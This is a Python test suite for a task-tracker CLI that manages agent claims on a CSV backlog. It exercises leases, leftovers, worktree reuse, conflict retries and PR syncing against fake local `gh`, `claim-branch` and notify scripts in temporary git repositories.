#!/usr/bin/env python3
"""Tests for routines/bin/tracker: python3 routines/ready/test_tracker.py
No network: a fake `gh` serves the tracker CSV from a local file (real sha1, 409 on a stale sha, one injectable race), a fake
`claim-branch` creates the branch in a local bare repo, and the code repo is a temp git repo, so worktrees are real."""
import argparse
import csv
import datetime as dt
import hashlib
import importlib.machinery
import importlib.util
import io
import contextlib
import json
import os
import re
import subprocess
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
TRACKER = os.path.join(HERE, "..", "bin", "tracker")
HEADER = ["Task ID", "Title", "Milestone", "Owner", "Status", "Depends on", "Open Qs",
          "Holder", "Environment", "Run", "Branch", "PR", "Blocker", "Next step", "Updated"]

FAKE_GH = r'''#!/usr/bin/env python3
import base64, hashlib, json, os, sys, urllib.parse
D, a = os.environ["FAKE_GH_DIR"], sys.argv[1:]
open(D + "/gh.log", "a").write(" ".join(a) + "\n")
csvp = D + "/tracker.csv"
def sha(b): return hashlib.sha1(b).hexdigest()
def contents_target(args):
    url = next((x for x in args if "/contents/" in x), "")
    path = urllib.parse.unquote(url.split("/contents/", 1)[1].split("?", 1)[0])
    if path.startswith("proofs/"):
        return os.path.join(D, path), True
    return (D + "/other.csv" if "other.csv" in url else csvp), False
if a[:2] == ["pr", "list"] and os.path.exists(D + "/pr_list.err"):
    sys.stderr.write(open(D + "/pr_list.err").read()); sys.exit(1)
if a[:2] in (["pr", "list"], ["pr", "view"]) and (os.environ.get("FAKE_GH_PR_FAIL") or os.path.exists(D + "/pr.fail")):
    sys.stderr.write("error connecting to api.github.com\n"); sys.exit(1)
if a[:2] == ["pr", "list"]:
    sys.stdout.write(open(D + "/prs.json").read() if os.path.exists(D + "/prs.json") else "[]")
elif a[0] == "api" and "PUT" in a:
    body = json.load(sys.stdin)
    target, is_proof = contents_target(a)
    if is_proof:
        exists = os.path.exists(target)
        if exists:
            cur = open(target, "rb").read()
            if body.get("sha") != sha(cur):
                sys.stderr.write("gh: sha does not match (HTTP 409)\n"); sys.exit(1)
        elif body.get("sha"):
            sys.stderr.write("gh: sha does not match (HTTP 409)\n"); sys.exit(1)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        open(target, "wb").write(base64.b64decode(body["content"]))
        print(json.dumps({"content": {"sha": sha(open(target, "rb").read())}}))
    else:
        race = os.environ.get("FAKE_GH_RACE")  # another writer lands first, once
        if race and not os.path.exists(D + "/race.done"):
            open(D + "/race.done", "w").close()
            os.replace(race, csvp)
            sys.stderr.write("gh: tracker.csv does not match (HTTP 409)\n"); sys.exit(1)
        cur = open(csvp, "rb").read()
        if body["sha"] != sha(cur):
            sys.stderr.write("gh: sha does not match (HTTP 409)\n"); sys.exit(1)
        open(csvp, "wb").write(base64.b64decode(body["content"]))
        open(D + "/put_messages.jsonl", "a").write(json.dumps({"message": body.get("message", "")}) + "\n")
        print(json.dumps({"content": {"sha": sha(open(csvp, "rb").read())}}))
elif a[0] == "api" and "/contents/" in " ".join(a):
    target, is_proof = contents_target(a)
    if not os.path.exists(target):
        sys.stderr.write("gh: Not Found (HTTP 404)\n"); sys.exit(1)
    raw = open(target, "rb").read()
    b64 = base64.encodebytes(raw).decode()
    print(json.dumps({"sha": sha(raw), "encoding": "base64", "content": b64}))
elif a[0] == "api" and "matching-refs" in " ".join(a):
    prefix = "refs/heads/" + a[-1].split("/heads/", 1)[1]
    refs = json.load(open(D + "/refs.json")) if os.path.exists(D + "/refs.json") else []
    print(json.dumps([r for r in refs if r["ref"].startswith(prefix)]))
elif a[:2] == ["pr", "view"]:
    repo = a[a.index("-R") + 1] if "-R" in a else "acme/app"
    num = a[2]
    key = f"{repo}#{num}"
    pv = json.load(open(D + "/pr_views.json")) if os.path.exists(D + "/pr_views.json") else {}
    info = pv.get(key) or pv.get(f"#{num}") or pv.get(str(num))
    if info is None and repo == "acme/app" and os.path.exists(D + "/prs.json"):
        prs = json.load(open(D + "/prs.json"))
        hit = next((p for p in prs if str(p.get("number")) == str(num)), None)
        if hit:
            info = {"number": hit["number"], "state": "MERGED" if hit.get("mergedAt") else "OPEN",
                    "mergedAt": hit.get("mergedAt"), "mergeCommit": hit.get("mergeCommit"),
                    "body": hit.get("body", ""), "files": hit.get("files", []),
                    "headRefName": hit.get("headRefName", "")}
    if info is None and os.path.exists(D + "/xmerged.json"):
        xm = json.load(open(D + "/xmerged.json"))
        if key in xm and xm[key]:
            v = xm[key]
            info = v if isinstance(v, dict) else {"number": int(num), "state": "MERGED", "mergedAt": v,
                                                   "mergeCommit": None, "body": "", "files": [], "headRefName": ""}
    if "-q" in a:
        print((info or {}).get("mergedAt") or "")
    elif info is None:
        sys.stderr.write(f"GraphQL: Could not resolve to a PullRequest with the number of {num}.\n"); sys.exit(1)
    else:
        print(json.dumps(info))
elif a[0] == "api" and "/git/commits/" in a[-1]:
    print(json.dumps({"committer": {"date": json.load(open(D + "/commits.json"))[a[-1].rsplit("/", 1)[1]]}}))
elif a[0] == "api" and "/pulls?" in a[-1]:
    if os.path.exists(D + "/rest_pulls.err"):
        sys.stderr.write(open(D + "/rest_pulls.err").read()); sys.exit(1)
    q = urllib.parse.parse_qs(urllib.parse.urlsplit(a[-1]).query)
    page = int((q.get("page") or ["1"])[0])
    per_page = int((q.get("per_page") or ["100"])[0])
    items = json.load(open(D + "/rest_pulls.json")) if os.path.exists(D + "/rest_pulls.json") else []
    print(json.dumps(items[(page - 1) * per_page:page * per_page]))
else:
    sys.stderr.write("fake gh: unexpected " + " ".join(a) + "\n"); sys.exit(1)
'''
FAKE_CB = r'''#!/usr/bin/env bash
echo "$*" >> "$FAKE_GH_DIR/cb.log"
[ -n "${FAKE_CB_EXIT:-}" ] && { echo "claim-branch: held" >&2; exit "$FAKE_CB_EXIT"; }
case "$1" in
  --release) [ -f "$FAKE_GH_DIR/keep" ] && { echo "claim-branch: could not take back X" >&2; exit 3; }; git -C "$FAKE_ORIGIN" branch -qD "$3" 2>/dev/null; echo released ;;
  --resume) echo "CLAIM_HOURS=${CLAIM_HOURS:-12} cwd=$PWD" >> "$FAKE_GH_DIR/cb.log"   # claim-branch refuses a claim commit younger than CLAIM_HOURS
            [ -f "$FAKE_GH_DIR/tip_age" ] && [ "$(cat "$FAKE_GH_DIR/tip_age")" -lt "${CLAIM_HOURS:-12}" ] && { echo "claim-branch: claimed $(cat "$FAKE_GH_DIR/tip_age")h ago, someone holds the task" >&2; exit 3; }
            echo "noise line"; echo 2222222222222222222222222222222222222222 ;;
  *) git -C "$FAKE_ORIGIN" branch "$2" main && echo 1111111111111111111111111111111111111111 ;;
esac
'''
FAKE_NOTIFY = '#!/usr/bin/env bash\n[ -f "$FAKE_GH_DIR/notify.fail" ] && exit 1\ncat >> "$FAKE_GH_DIR/notify.log"; echo "---" >> "$FAKE_GH_DIR/notify.log"\n'


def load_module():
    loader = importlib.machinery.SourceFileLoader("tracker_mod", TRACKER)
    spec = importlib.util.spec_from_loader("tracker_mod", loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


def ago(hours):
    return (dt.datetime.now(dt.timezone.utc) - dt.timedelta(hours=hours)).strftime("%Y-%m-%dT%H:%MZ")


def row(task, title="Thing", status="Not started", **kw):
    r = dict.fromkeys(HEADER, "")
    r.update({"Task ID": task, "Title": title, "Status": status, "Milestone": "M1", "Owner": "Eng"})
    r.update(kw)
    return r


def render(rows, header=HEADER, eol="\n"):
    buf = io.StringIO()
    w = csv.writer(buf, lineterminator=eol)
    w.writerow(header)
    for r in rows:
        w.writerow([r.get(h, "") for h in header])
    return buf.getvalue()


def readf(path, mode="r"):
    with open(path, mode) as f:
        return f.read()


def writef(path, text, mode="w"):
    with open(path, mode, newline="" if "b" not in mode else None) as f:
        f.write(text)


def sh(*cmd, cwd=None):
    return subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, check=True).stdout.strip()


class Sandbox(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        d = self.d = self.tmp.name
        self.fake = os.path.join(d, "fake")
        self.bin = os.path.join(d, "bin")
        for p in (self.fake, self.bin, os.path.join(d, "cwd"), os.path.join(d, "conf")):
            os.makedirs(p)
        for name, text in (("gh", FAKE_GH), ("claim-branch", FAKE_CB), ("notify", FAKE_NOTIFY)):
            writef(os.path.join(self.bin, name), text)
            os.chmod(os.path.join(self.bin, name), 0o755)
        self.origin = os.path.join(d, "acme", "app.git")
        os.makedirs(os.path.dirname(self.origin))
        sh("git", "init", "-q", "--bare", "-b", "main", self.origin)
        self.clones = {}
        for who in ("a", "b"):
            c = self.clones[who] = os.path.join(d, "clone-" + who)
            sh("git", "clone", "-q", self.origin, c)
            sh("git", "config", "user.email", "t@example.invalid", cwd=c)
            sh("git", "config", "user.name", "t", cwd=c)
            if who == "a":
                writef(os.path.join(c, "f.txt"), "1")
                sh("git", "add", "f.txt", cwd=c)
                sh("git", "commit", "-qm", "init", cwd=c)
                sh("git", "push", "-q", "origin", "HEAD:main", cwd=c)
            else:
                sh("git", "fetch", "-q", "origin", cwd=c)
        self.conf_extra = ""
        self.write_conf()
        self.env = {**os.environ, "PATH": self.bin + os.pathsep + os.environ["PATH"], "HOME": d, "FAKE_GH_DIR": self.fake,
                    "FAKE_ORIGIN": self.origin, "TRACKER_CLAIM_BRANCH": os.path.join(self.bin, "claim-branch"),
                    "TRACKER_RETRY_SCALE": "0", "TRACKER_CONF_DIR": os.path.join(d, "conf"), "DECISIONS_DIR": os.path.join(d, "decisions")}
        self.feed_path = os.path.join(d, "decisions", "feed.json")
        self.feed()
        for k in ("CLAUDE_CODE_HOST_SESSION_ID", "CLAUDE_CODE_SESSION_ID", "AGENT_OVERLAY_DIR", "TRACKER_PROJECT", "AGENT_SETUP_ENV"):
            self.env.pop(k, None)
        self.put([])

    def feed(self, age=0, projects=("proj-a",), raw=None):
        """decision-bridge's feed: what tells `block` that a card will come."""
        os.makedirs(os.path.dirname(self.feed_path), exist_ok=True)
        with open(self.feed_path, "w") as fh:
            fh.write(raw if raw is not None else json.dumps({"generatedAt": int((time.time() - age) * 1000), "readProjects": list(projects), "cards": []}))

    def tearDown(self):
        self.tmp.cleanup()

    def write_conf(self):
        for who, clone in self.clones.items():
            writef(os.path.join(self.d, "conf", f"proj-{who}.conf"), (f"TRACKER_REPO=acme/tracker\nTRACKER_PATH=backlog.csv\nCODE_REPO=acme/app\nREPO_DIR={clone}\nWORK_BASE=main\n"
                        f"NOTIFY_CMD={self.bin}/notify\n{self.conf_extra}"))

    def put(self, rows, **kw):
        writef(os.path.join(self.fake, "tracker.csv"), render(rows, **kw))

    def rows(self):
        return {r["Task ID"]: r for r in csv.DictReader(io.StringIO(readf(os.path.join(self.fake, "tracker.csv")), newline=""))}

    def log(self, name):
        p = os.path.join(self.fake, name)
        return readf(p) if os.path.exists(p) else ""

    def tracker(self, *args, who="A", cwd=None, env=None):
        e = {**self.env, "TRACKER_ENV": "laptop" if who == "A" else "vps", "TRACKER_RUN": "run" + who, **(env or {})}
        conf = os.path.join(self.d, "conf", f"proj-{who.lower()}.conf")
        return subprocess.run([sys.executable, TRACKER, *args, "--conf", conf], cwd=cwd or os.path.join(self.d, "cwd"),
                              env=e, capture_output=True, text=True)

    def branch_on_remote(self, name, hours_old):
        """A branch pushed to origin and listed by the fake GitHub, with its tip commit dated hours_old ago."""
        sha = sh("git", "rev-parse", "main", cwd=self.origin)
        if subprocess.run(["git", "-C", self.origin, "rev-parse", "-q", "--verify", "refs/heads/" + name], capture_output=True).returncode:
            sh("git", "branch", name, "main", cwd=self.origin)
        for fn, init, upd in (("refs.json", [], lambda v: v + [{"ref": "refs/heads/" + name, "object": {"sha": sha}}]),
                              ("commits.json", {}, lambda v: {**v, sha: (dt.datetime.now(dt.timezone.utc) - dt.timedelta(hours=hours_old)).strftime("%Y-%m-%dT%H:%M:%SZ")})):
            p = os.path.join(self.fake, fn)
            cur = json.loads(readf(p)) if os.path.exists(p) else init
            writef(p, json.dumps(upd(cur)))


class RoundTrip(Sandbox):
    def cfg(self):
        mod = load_module()
        return mod, mod.load_conf(argparse.Namespace(conf=os.path.join(self.d, "conf", "proj-a.conf"), project=None))

    def test_01_roundtrip_is_byte_identical(self):
        mod, cfg = self.cfg()
        base = [row("T-101", 'Needs "quotes", commas', Next_step=""), row("T-102", "multi\nline\r\ntitle é—日本 ✓")]
        for kw in ({}, {"eol": "\r\n"}):
            text = render([{**r, "Next step": "a, b"} for r in base], **kw)
            for variant in (text, text.rstrip("\r\n"), "﻿" + text):
                self.assertEqual(mod.Table(variant, cfg).dump(), variant)
        # through the CLI: a read-only command writes nothing, a write changes only its own row's line
        self.put([row("T-101", "x, y"), row("T-102", "é\nz")])
        before = readf(os.path.join(self.fake, "tracker.csv"), "rb")
        self.assertEqual(self.tracker("next").returncode, 0)
        self.assertNotIn("PUT", self.log("gh.log"))
        self.assertEqual(readf(os.path.join(self.fake, "tracker.csv"), "rb"), before)

    def test_01b_a_write_touches_only_its_row(self):
        self.put([row("T-101", "keep, this"), row("T-102", "é\nz")])
        mod, cfg = self.cfg()
        t = mod.Table(readf(os.path.join(self.fake, "tracker.csv")), cfg)
        original = t.dump()
        t.set(t.find("T-102"), "Holder", "x:y:z")
        out = t.dump()
        self.assertNotEqual(out, original)
        self.assertTrue(out.startswith(original.split("\n")[0] + "\n" + "T-101,\"keep, this\""))


class Behaviour(Sandbox):
    def test_02_routine_holds_task_second_holder_skips_it(self):
        self.put([row("T-101", status="Building", Holder="routine:r1:abc123", Environment="routine", Run="r1", Branch="feat/t101-thing", Updated=ago(1)),
                  row("T-102", "Other")])
        r = self.tracker("next", who="B")
        self.assertEqual(r.stdout.splitlines()[0], "NEXT NEW T-102", r.stdout + r.stderr)
        self.assertIn("HELD T-101 | routine:r1:abc123 | routine | r1 | updated 1h ago | skip: held by", r.stdout)
        c = self.tracker("claim", "T-101", who="B")
        self.assertEqual(c.returncode, 3, c.stderr)
        self.assertIn("routine:r1:abc123", c.stderr)
        self.assertEqual(self.log("cb.log"), "")

    def test_03_lease_three_hours_held_seven_hours_leftover(self):
        for hours, kind in ((3, "HELD"), (7, "LEFTOVER")):
            self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(hours))])
            out = self.tracker("next").stdout
            self.assertIn(f"{kind} T-101", out)
        self.assertEqual(out.splitlines()[0], "NEXT LEFTOVER T-101")

    def assert_hook_parses(self, line, branch, sha):
        """The CLAIMED line must satisfy token-guard's dispatch regexes, or every builder prompt built from it is refused."""
        m = re.search(r"\bbranch\s+`?([\w.-]+/[\w./-]+?)`?(?=\.?(?:[\s,;)]|$))", line)
        self.assertTrue(m and m.group(1) == branch, line)
        m = re.search(r"\bclaim\s+`?([0-9a-f]{7,40})\b", line)
        self.assertTrue(m and m.group(1) == sha, line)

    def test_04_leftover_first_then_resume(self):
        self.branch_on_remote("feat/t101-thing", 9)
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9)), row("T-102", "Next one")])
        c = self.tracker("claim", "T-102")
        self.assertEqual(c.returncode, 4, c.stderr)
        self.assertIn("leftover first: T-101", c.stderr)
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("--resume acme/app feat/t101-thing", self.log("cb.log"))
        self.assert_hook_parses(r.stdout, "feat/t101-thing", "2" * 40)
        got = self.rows()["T-101"]
        self.assertEqual((got["Status"], got["Branch"], got["Environment"], got["Run"]), ("Claimed", "feat/t101-thing", "laptop", "runA"))
        self.assertRegex(got["Holder"], r"^laptop:runA:[0-9a-f]{6}$")
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-thing")
        claim = json.loads(readf(os.path.join(sh("git", "rev-parse", "--absolute-git-dir", cwd=wt), "tracker-claim")))
        self.assertEqual((claim["task"], claim["holder"], claim["project"]), ("T-101", got["Holder"], "proj-a"))
        self.assertEqual(self.tracker("next", who="B").stdout.splitlines()[0], "NEXT NEW T-102")

    def test_04z_a_leftover_waiting_for_its_planner_does_not_refuse_another_claim(self):
        """T-322: build-dispatch skips it, so refusing the row it picked instead stopped the whole lane."""
        self.branch_on_remote("feat/t101-thing", 9)
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9)), row("T-102", "Next one")])
        state = os.path.join(self.env["HOME"], "bts"); os.makedirs(os.path.join(state, "planner"))
        mk = os.path.join(state, "planner", "proj-a.T-101")
        with open(mk, "w") as fh:
            fh.write("back")
        env = {"BUILD_TASK_STATE_DIR": state}
        old = time.time() - 10 * 3600; os.utime(mk, (old, old))   # the card changed after it was sent back: ready again, so first
        c = self.tracker("claim", "T-102", env=env)
        self.assertEqual(c.returncode, 4, c.stderr); self.assertIn("leftover first: T-101", c.stderr)
        os.utime(mk)
        c = self.tracker("claim", "T-102", env=env)
        self.assertEqual(c.returncode, 0, c.stderr)

    def test_04a_leftover_resumes_its_branch_from_an_older_branch_format(self):
        # 2026-11-27: Oplify moved task/issue-N-* to feat/tN-*; an in-review row on the old branch must resume it, not start over
        self.branch_on_remote("task/issue-101-thing", 9)
        self.put([row("T-101", status="In review", Holder="x:y:z", Branch="task/issue-101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("--resume acme/app task/issue-101-thing", self.log("cb.log"))
        self.assertEqual(self.rows()["T-101"]["Branch"], "task/issue-101-thing")

    def test_04b_leftover_between_lease_and_claim_hours_resumes(self):
        # 2026-10: a 7h-old leftover was offered by `next`, but claim-branch's 12h CLAIM_HOURS refused the resume
        self.branch_on_remote("feat/t101-thing", 7)
        writef(os.path.join(self.fake, "tip_age"), "7")  # the branch tip is a claim commit 7h old
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(7)), row("T-102", "Next one")])
        self.assertEqual(self.tracker("next").stdout.splitlines()[0], "NEXT LEFTOVER T-101")
        r = self.tracker("claim", "T-101", env={"TRACKER_AGENT": "codex"})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("CLAIM_HOURS=6", self.log("cb.log"))
        self.assertEqual(self.rows()["T-101"]["Agent"], "codex@laptop")  # claim records who builds it
        writef(os.path.join(self.fake, "tip_age"), "3")  # a claim commit younger than the lease still refuses
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(7))])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 3)

    def test_04c_leftover_reuses_worktree_at_another_path(self):
        self.branch_on_remote("feat/t101-thing", 9)
        old = os.path.join(self.d, "elsewhere", "old-run")
        sh("git", "fetch", "-q", "origin", cwd=self.clones["a"])
        sh("git", "worktree", "add", "--track", "-B", "feat/t101-thing", old, "origin/feat/t101-thing", cwd=self.clones["a"])
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(os.path.realpath(re.search(r"worktree=(\S+)", r.stdout).group(1)), os.path.realpath(old))
        gd = sh("git", "rev-parse", "--absolute-git-dir", cwd=old)
        self.assertEqual(json.loads(readf(os.path.join(gd, "tracker-claim")))["task"], "T-101")
        self.assertFalse(os.path.exists(os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-thing")))

    def test_04c2_leftover_adopts_the_dead_runs_dirty_worktree(self):
        # 2026-11-06: T-137/142/143 were leftovers whose dead run left uncommitted files: claim-branch --resume ran from the
        # clone, so worktree-holds counted that very worktree as someone else's unsaved work and refused (exit 3) for 72h
        self.branch_on_remote("feat/t101-thing", 9)
        old = os.path.join(self.d, "elsewhere", "old-run")
        sh("git", "fetch", "-q", "origin", cwd=self.clones["a"])
        sh("git", "worktree", "add", "--track", "-B", "feat/t101-thing", old, "origin/feat/t101-thing", cwd=self.clones["a"])
        writef(os.path.join(old, "half-done.txt"), "wip")
        tree = sh("git", "rev-parse", "feat/t101-thing^{tree}", cwd=self.origin)
        claim = sh("git", "-c", "user.email=t@t", "-c", "user.name=t", "commit-tree", tree, "-p", "feat/t101-thing", "-m", "claim", cwd=self.origin)
        sh("git", "update-ref", "refs/heads/feat/t101-thing", claim, cwd=self.origin)   # what claim-branch --resume pushes
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        cwd = re.search(r"cwd=(\S+)", self.log("cb.log")).group(1)
        self.assertEqual(os.path.realpath(cwd), os.path.realpath(old))
        self.assertEqual(readf(os.path.join(old, "half-done.txt")), "wip")
        self.assertEqual(sh("git", "rev-parse", "HEAD", cwd=old), claim)

    def test_04c3_leftover_from_another_machine_restores_its_wip_snapshot(self):
        # 2026-11-06: a laptop run died with an unpushed commit and uncommitted files; its wip-save Stop hook had pushed them
        # to refs/wip/<branch>. The VPS claim of the leftover starts a fresh worktree and must start from that work.
        self.branch_on_remote("feat/t101-thing", 9)
        wip = os.path.abspath(os.path.join(HERE, "..", "..", "claude-remote-hooks", "wip-save.py"))
        pol = os.path.join(self.d, "policy.json")
        writef(pol, json.dumps({"repos": {"acme/app": {"bases": ["main"], "branch": r"^feat/t(\d+)-"}}}))
        env = {"WIP_SAVE": wip, "TOKEN_GUARD_POLICY": pol, "TOKEN_GUARD_DEFAULTS": os.path.join(self.d, "none.json")}
        b = self.clones["b"]
        sh("git", "fetch", "-q", "origin", cwd=b)
        sh("git", "checkout", "-q", "-b", "feat/t101-thing", "origin/feat/t101-thing", cwd=b)
        writef(os.path.join(b, "done.txt"), "committed")
        sh("git", "add", "done.txt", cwd=b)
        sh("git", "commit", "-qm", "feat: half", cwd=b)
        writef(os.path.join(b, "half-done.txt"), "wip")
        subprocess.run([sys.executable, wip, "--save"], cwd=b, env={**self.env, **env}, check=True, capture_output=True)
        self.assertTrue(sh("git", "rev-parse", "refs/wip/feat/t101-thing", cwd=self.origin))
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-thing", Updated=ago(9))])
        r = self.tracker("claim", "T-101", env=env)
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = re.search(r"worktree=(\S+)", r.stdout).group(1)
        self.assertEqual(readf(os.path.join(wt, "half-done.txt")), "wip")
        self.assertEqual(readf(os.path.join(wt, "done.txt")), "committed")
        self.assertIn("?? half-done.txt", sh("git", "status", "--porcelain", cwd=wt))
        self.assertIn("restored refs/wip/feat/t101-thing", r.stderr)

    def test_04d_leftover_whose_derived_branch_is_a_merged_pr_head_gets_a_suffix(self):
        # a "Part of T-101" PR merged from feat/t101-thing and the branch was kept: claiming the leftover must not reuse that name
        self.branch_on_remote("feat/t101-thing", 30)
        writef(os.path.join(self.fake, "prs.json"), json.dumps([{"number": 13, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T11:00:00Z",
                                                                  "body": "Part of T-101\nLeft: wire up the webhook\n"}]))
        self.put([row("T-101", status="Building", Updated=ago(9), **{"Next step": "wire up the webhook"})])
        self.assertIn("LEFTOVER T-101", self.tracker("next").stdout)
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("CLAIMED T-101 branch feat/t101-thing-2 claim 1111111111111111111111111111111111111111 worktree=", r.stdout)
        self.assert_hook_parses(r.stdout, "feat/t101-thing-2", "1" * 40)
        self.assertIn("acme/app feat/t101-thing-2 main", self.log("cb.log"))
        self.assertEqual(self.rows()["T-101"]["Branch"], "feat/t101-thing-2")

    def test_04e_new_row_whose_derived_branch_is_taken_skips_to_the_next_free_suffix(self):
        self.branch_on_remote("feat/t101-thing", 30)
        self.branch_on_remote("feat/t101-thing-2", 30)
        self.put([row("T-101")])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Branch"], "feat/t101-thing-3")

    def test_05_takeover_stops_old_holder(self):
        self.put([row("T-101", "Alpha")])
        r = self.tracker("claim", "T-101")
        self.assertEqual(r.returncode, 0, r.stderr)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        self.assertEqual(self.tracker("check", cwd=wt).returncode, 0)
        rows = self.rows()
        rows["T-101"]["Updated"] = ago(7)  # A went silent
        self.put(list(rows.values()))
        self.branch_on_remote("feat/t101-alpha", 7)
        b = self.tracker("claim", "T-101", who="B")
        self.assertEqual(b.returncode, 0, b.stderr)
        chk = self.tracker("check", cwd=wt)
        self.assertEqual(chk.returncode, 5)
        self.assertIn("taken over by vps:runB:", chk.stderr)
        self.assertIn("(vps, runB)", chk.stderr)
        beat = self.tracker("beat", "T-101", "--next", "still here", cwd=wt)
        self.assertEqual(beat.returncode, 5, beat.stderr)
        self.assertIn("not your row: held by vps:runB:", beat.stderr)
        self.assertNotEqual(self.rows()["T-101"]["Next step"], "still here")

    def test_06_crash_between_branch_and_row(self):
        self.branch_on_remote("feat/t102-other", 10)
        self.put([row("T-101", "First"), row("T-102", "Other")])
        r = self.tracker("next")
        self.assertEqual(r.stdout.splitlines()[0], "NEXT LEFTOVER T-102", r.stdout + r.stderr)
        got = self.rows()["T-102"]
        self.assertEqual((got["Status"], got["Holder"], got["Branch"]), ("Claimed", "", "feat/t102-other"))
        self.assertIn("LEFTOVER T-102", r.stdout)
        # a fresh branch tip: the claimer may still be about to write its row, so it stays held for ORPHAN_GRACE
        # (= claim-branch LIVE_HOURS, 2h): 1.5h old is still held, or `claim` would refuse what `next` offered
        self.branch_on_remote("feat/t101-first", 1.5)
        self.assertIn("HELD T-101 | unknown", self.tracker("next").stdout)

    def test_06b_orphan_branch_past_grace_is_a_leftover_not_a_6h_hold(self):
        # 2026-12-09: a stopped session's branch (no holder) held agent-setup's one slot for the whole 6h lease
        self.branch_on_remote("feat/t101-first", 2.5)
        self.put([row("T-101", "First"), row("T-102", "Other")])
        r = self.tracker("next")
        self.assertEqual(r.stdout.splitlines()[0], "NEXT LEFTOVER T-101", r.stdout + r.stderr)
        self.assertNotIn("AT CAP", r.stdout)
        # a holder inside the lease is still held, however old the branch
        self.put([row("T-101", status="Building", Holder="x:y:z", Branch="feat/t101-first", Updated=ago(2)), row("T-102", "Other")])
        self.assertIn("HELD T-101 | x:y:z", self.tracker("next").stdout)

    def test_07_two_writers_409_retry_keeps_both(self):
        self.put([row("T-101", "A"), row("T-102", "B")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        self.assertEqual(self.tracker("claim", "T-102", who="B").returncode, 0)
        rows = self.rows()
        rows["T-102"]["Next step"] = "written by B while A was mid-write"
        race = os.path.join(self.d, "race.csv")
        writef(race, render(list(rows.values())))
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-a")
        r = self.tracker("beat", "T-101", "--next", "from A", cwd=wt, env={"FAKE_GH_RACE": race})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("sha conflict, retry 1/5", r.stderr)
        final = self.rows()
        self.assertEqual(final["T-101"]["Next step"], "from A")
        self.assertEqual(final["T-102"]["Next step"], "written by B while A was mid-write")

    def test_08_409_where_other_writer_took_the_row(self):
        self.put([row("T-101", "A")])
        rows = self.rows()
        rows["T-101"].update(Status="Claimed", Holder="other:runX:aaaaaa", Environment="other", Run="runX", Branch="feat/t101-a", Updated=ago(0))
        race = os.path.join(self.d, "race.csv")
        writef(race, render(list(rows.values())))
        r = self.tracker("claim", "T-101", env={"FAKE_GH_RACE": race})
        self.assertEqual(r.returncode, 3, r.stderr)
        self.assertEqual(self.rows()["T-101"]["Holder"], "other:runX:aaaaaa")

    def test_09_merged_prs_win(self):
        self.put([row("T-101"), row("T-102"), row("T-103"), row("T-104")])
        prs = [{"number": 12, "headRefName": "feat/t101-thing", "mergedAt": "2026-10-30T10:15:42Z", "body": "## Summary\nx\n- Closes T-101\n"},
               {"number": 13, "headRefName": "feat/t102-thing", "mergedAt": "2026-10-30T11:00:00Z", "body": "Part of T-102\nLeft: wire up the webhook\n"},
               {"number": 14, "headRefName": "feat/t103-thing", "mergedAt": "2026-10-30T12:00:00Z", "body": "**Closes** T-103, T-104\n"}]
        writef(os.path.join(self.fake, "prs.json"), json.dumps(prs))
        r = self.tracker("sync")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("T-101 Not started -> Done (#12 Closes)", r.stdout)
        rows = self.rows()
        self.assertEqual((rows["T-101"]["Status"], rows["T-101"]["PR"], rows["T-101"]["Updated"]), ("Done", "#12", "2026-10-30T10:15Z"))
        self.assertEqual((rows["T-103"]["Status"], rows["T-104"]["Status"]), ("Done", "Done"))
        self.assertEqual((rows["T-102"]["Status"], rows["T-102"]["Holder"], rows["T-102"]["Next step"]), ("Building", "", "wire up the webhook"))
        self.assertEqual(self.log("gh.log").count("-X PUT"), 1)
        out = self.tracker("next").stdout
        self.assertIn("NEXT LEFTOVER T-102", out)
        self.assertIn("LEFTOVER T-102 | Thing |  | #13 | wire up the webhook |", out)

    def test_10_founder_block_sends_no_text_his_card_is_the_message(self):
        """T-177, messaging standard item 4: decision-bridge turns a founder ask into a card; the 6-line BLOCKED text repeated it."""
        self.put([row("T-101", "Alpha")])
        self.assertEqual(self.tracker("claim", "T-101").returncode, 0)
        wt = os.path.join(self.clones["a"], ".claude", "worktrees", "feat-t101-alpha")
        r = self.tracker("block", "T-101", "need the DNS login; add it to the vault", "--needs", "founder", "--class", "access", "--default", "keep the old record", "--why", "access", cwd=wt)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.log("notify.log"), "")
        self.assertIn("blocked T-101: his Telegram card is the message", r.stdout)
